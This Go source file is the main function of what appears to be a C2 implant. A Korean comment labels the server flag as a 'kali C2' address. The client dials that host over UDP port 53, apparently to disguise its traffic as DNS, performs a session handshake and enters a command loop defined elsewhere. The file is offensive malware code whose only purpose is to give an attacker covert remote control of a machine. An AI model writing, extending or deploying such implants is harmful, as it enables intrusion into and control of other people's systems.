package main

import (
	"flag"
	"log"
	"net"

	"rhkwp/protocol"
)

const quicPort = 443

func main() {
	remote := flag.String("server", "192.168.204.128", "kali C2 주소")
	flag.Parse()
	ip := net.ParseIP(*remote)
	if ip == nil {
		log.Fatalf("bad server ip: %s", *remote)
	}
	uc, err := net.DialUDP("udp4", nil, &net.UDPAddr{IP: ip, Port: 53})
	if err != nil {
		log.Fatal(err)
	}
	c := &client{conn: uc, host: ip, defrag: protocol.NewDefrag()}
	if err := c.hello(); err != nil {
		log.Fatal(err)
	}
	log.Printf("session %04x established", c.sid)
	if err := c.loop(); err != nil {
		log.Fatal(err)
	}
}
